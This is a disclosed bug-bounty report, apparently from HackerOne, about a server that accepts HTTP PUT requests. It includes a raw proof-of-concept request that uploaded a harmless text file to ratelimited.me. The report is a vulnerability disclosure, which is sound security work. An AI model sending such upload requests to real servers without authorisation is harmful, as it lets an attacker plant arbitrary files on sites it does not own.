---
title: "HTTP PUT method enabled"
type: raw-vuln-report
source: hackerone
program: ratelimited
platform_id: "369581"
url: https://hackerone.com/reports/369581
severity: critical
state: closed
published: 2018-12-11
submitted: 2018-06-21
fetched_at: 2026-11-04
immutable: true
---

# HTTP PUT method enabled

## Report Details
- **Report ID**: 369581
- **URL**: https://hackerone.com/reports/369581
- **State**: Closed
- **Severity**: critical
- **Submitted**: 2018-06-21T15:57:50.449Z
- **Disclosed**: 2018-12-11T15:55:47.812Z

## Reporter
- **Username**: emitrani
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: ratelimited

## Vulnerability Information
Hi security team,

**Summary:** It is possible to upload files to the server using the PUT method

## Steps To Reproduce:

1. I used the following request:

```
PUT /emitrani.txt HTTP/1.1
Host: ratelimited.me
Content-Length: 10
Connection: close

emitrani POC
```
Now a file exists at https://ratelimited.me/emitrani.txt
with contents of the put request.

## Impact

Anyone can upload files to the server.

Regards,
Eray

## Attachments
No attachments
